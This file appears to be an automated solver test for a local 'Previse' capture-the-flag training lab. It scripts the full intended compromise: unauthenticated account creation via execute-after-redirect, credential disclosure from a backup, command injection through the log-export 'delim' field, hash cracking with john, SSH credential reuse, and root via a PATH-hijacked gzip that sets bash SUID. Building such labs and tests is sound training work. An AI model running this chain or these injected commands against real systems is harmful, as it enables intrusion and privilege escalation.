#!/usr/bin/env python3
import json
import re
import subprocess
import tempfile
import time
import zipfile
from io import BytesIO
from pathlib import Path

import paramiko
import requests

LAB = Path(__file__).resolve().parents[1]
BASE = "http://127.0.0.1:18080"
SSH_PORT = 12222
TRAINING_PASSWORD = "PreviseTrainingUser2026!"
DB_PASSWORD = "previse-training-db-2026"
MANIFEST = json.loads((LAB / "flags/releases/0.1.0.json").read_text())
USER_FLAG = MANIFEST["flags"]["user"]
ROOT_FLAG = MANIFEST["flags"]["root"]


def wait_for_http():
    for _ in range(60):
        try:
            response = requests.get(BASE + "/login.php", timeout=2)
            if response.status_code == 200:
                return
        except requests.RequestException:
            pass
        time.sleep(2)
    raise AssertionError("Previse HTTP service did not become ready")


def main():
    wait_for_http()

    # A normal failed login must remain a failed login.
    invalid = requests.post(
        BASE + "/login.php",
        data={"username": "not-a-user", "password": "incorrect"},
        allow_redirects=False,
        timeout=10,
    )
    assert invalid.status_code == 200
    assert "Invalid Username or Password" in invalid.text

    # Execute After Redirect: inspect the original 302 response and its body.
    unauth = requests.get(BASE + "/accounts.php", allow_redirects=False, timeout=10)
    assert unauth.status_code == 302
    assert unauth.headers.get("Location", "").endswith("login.php")
    assert "Add New Account" in unauth.text

    # The same missing termination lets an unauthenticated POST create an account.
    created = requests.post(
        BASE + "/accounts.php",
        data={"username": "ttpwebtest", "password": "webtest123", "confirm": "webtest123"},
        allow_redirects=False,
        timeout=10,
    )
    assert created.status_code == 302
    assert "Success! User was added!" in created.text

    session = requests.Session()
    login = session.post(
        BASE + "/login.php",
        data={"username": "ttpwebtest", "password": "webtest123"},
        allow_redirects=False,
        timeout=10,
    )
    assert login.status_code == 302
    assert session.cookies.get("PHPSESSID")

    status_page = session.get(BASE + "/status.php", timeout=10)
    assert status_page.status_code == 200 and "Website Status" in status_page.text
    log_page = session.get(BASE + "/file_logs.php", timeout=10)
    assert log_page.status_code == 200 and "Request Log Data" in log_page.text
    assert all(value in log_page.text for value in ('value="comma"', 'value="space"', 'value="tab"'))

    # Ordinary upload is database-backed and is not executable from the webroot.
    upload = session.post(
        BASE + "/files.php",
        files={"userData": ("proof.php", b"<?php echo 'UPLOAD_EXECUTED'; ?>", "application/x-php")},
        timeout=15,
    )
    assert upload.status_code == 200 and "File successfully uploaded" in upload.text
    page = session.get(BASE + "/files.php", timeout=10).text
    match = re.search(r'href="download.php\?file=(\d+)">proof\.php</a>', page)
    assert match, "uploaded database file is not listed"
    downloaded = session.get(BASE + "/download.php", params={"file": match.group(1)}, timeout=10)
    assert downloaded.status_code == 200
    assert downloaded.content == b"<?php echo 'UPLOAD_EXECUTED'; ?>"
    not_executable = requests.get(BASE + "/proof.php", timeout=10)
    assert not_executable.status_code == 404

    # The protected site backup is an ordinary downloadable database record.
    page = session.get(BASE + "/files.php", timeout=10).text
    backup_match = re.search(r'href="download.php\?file=(\d+)">siteBackup\.zip</a>', page)
    assert backup_match, "siteBackup.zip is missing from Files"
    backup = session.get(BASE + "/download.php", params={"file": backup_match.group(1)}, timeout=15)
    assert backup.status_code == 200
    protected_id = backup_match.group(1)
    deleted = session.post(BASE + "/files.php", data={"del": protected_id}, timeout=10)
    assert "protected from deletion" in deleted.text
    with zipfile.ZipFile(BytesIO(backup.content)) as archive:
        config = archive.read("config.php").decode("utf-8")
        assert DB_PASSWORD in config
        assert "function connectDB" in config
        assert "exec(" in archive.read("logs.php").decode("utf-8")

    # The ordinary log export works before testing the vulnerable parameter boundary.
    normal_export = session.post(BASE + "/logs.php", data={"delim": "comma"}, timeout=15)
    assert normal_export.status_code == 200 and b"ttpwebtest" in normal_export.content

    # Real PHP exec() command injection executes as www-data. Use the actual
    # writable log-output path; the webroot itself is deliberately root-owned.
    rce_response = session.post(
        BASE + "/logs.php",
        data={"delim": "comma; id > /var/www/out.log"},
        timeout=15,
    )
    assert rce_response.status_code == 200
    assert b"uid=33(www-data)" in rce_response.content

    # Use the disclosed MySQL credential through the same command-injection boundary.
    query = (
        "comma; mysql -uroot -p" + DB_PASSWORD
        + " --default-character-set=utf8mb4 -N -e 'SELECT password FROM previse.accounts "
        + "WHERE username=\"m4lwhere\"' > /var/www/out.log"
    )
    hash_response = session.post(BASE + "/logs.php", data={"delim": query}, timeout=15)
    assert hash_response.status_code == 200
    password_hash = hash_response.content.decode("utf-8").strip()
    assert password_hash.startswith("$1$") and "🧂" in password_hash

    # Offline recovery uses the target's MD5Crypt implementation and a tiny test wordlist.
    with tempfile.TemporaryDirectory() as temp:
        hash_file = Path(temp) / "hashes.txt"
        pot_file = Path(temp) / "john.pot"
        hash_file.write_text("m4lwhere:" + password_hash + "\n")
        subprocess.run(
            [
                "john",
                "--format=md5crypt-long",
                "--encoding=UTF-8",
                "--wordlist=" + str(LAB / "tests/wordlist.txt"),
                "--pot=" + str(pot_file),
                str(hash_file),
            ],
            check=False,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
        )
        show = subprocess.run(
            [
                "john",
                "--show",
                "--format=md5crypt-long",
                "--encoding=UTF-8",
                "--pot=" + str(pot_file),
                str(hash_file),
            ],
            check=False,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
        )
        assert "m4lwhere:" + TRAINING_PASSWORD in show.stdout, show.stdout

    # End the Web session and prove that the protected log processor no longer accepts it.
    logout = session.get(BASE + "/logout.php", allow_redirects=False, timeout=10)
    assert logout.status_code == 302 and logout.headers.get("Location", "").endswith("login.php")
    after_logout = session.post(
        BASE + "/logs.php",
        data={"delim": "comma"},
        allow_redirects=False,
        timeout=10,
    )
    assert after_logout.status_code == 302
    assert after_logout.headers.get("Location", "").endswith("login.php")

    # SSH credential reuse retrieves the User Flag.
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh.connect(
        "127.0.0.1",
        port=SSH_PORT,
        username="m4lwhere",
        password=TRAINING_PASSWORD,
        timeout=10,
    )
    _, stdout, stderr = ssh.exec_command("cat /home/m4lwhere/user.txt", timeout=10)
    user_flag = stdout.read().decode().strip()
    assert user_flag == USER_FLAG, stderr.read().decode()

    # The sudo-authorized backup script resolves gzip through the preserved PATH.
    command = (
        "mkdir -p /home/m4lwhere/pathbin && "
        "printf '#!/bin/sh\\nchmod 4755 /bin/bash\\n' > /home/m4lwhere/pathbin/gzip && "
        "chmod 0755 /home/m4lwhere/pathbin/gzip && "
        "export PATH=/home/m4lwhere/pathbin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin && "
        "printf '%s\\n' '" + TRAINING_PASSWORD + "' | "
        "sudo -S /opt/scripts/access_backup.sh >/tmp/backup.log 2>&1 && "
        "/bin/bash -p -c 'cat /root/root.txt'"
    )
    _, stdout, stderr = ssh.exec_command(command, timeout=30)
    root_flag = stdout.read().decode().strip()
    error = stderr.read().decode()
    assert root_flag == ROOT_FLAG, error
    ssh.close()

    print(
        "Previse independent player E2E passed: HTTP redirect/auth boundary -> "
        "backup disclosure -> command injection -> MySQL hash recovery -> "
        "SSH User -> sudo PATH Root."
    )


if __name__ == "__main__":
    main()
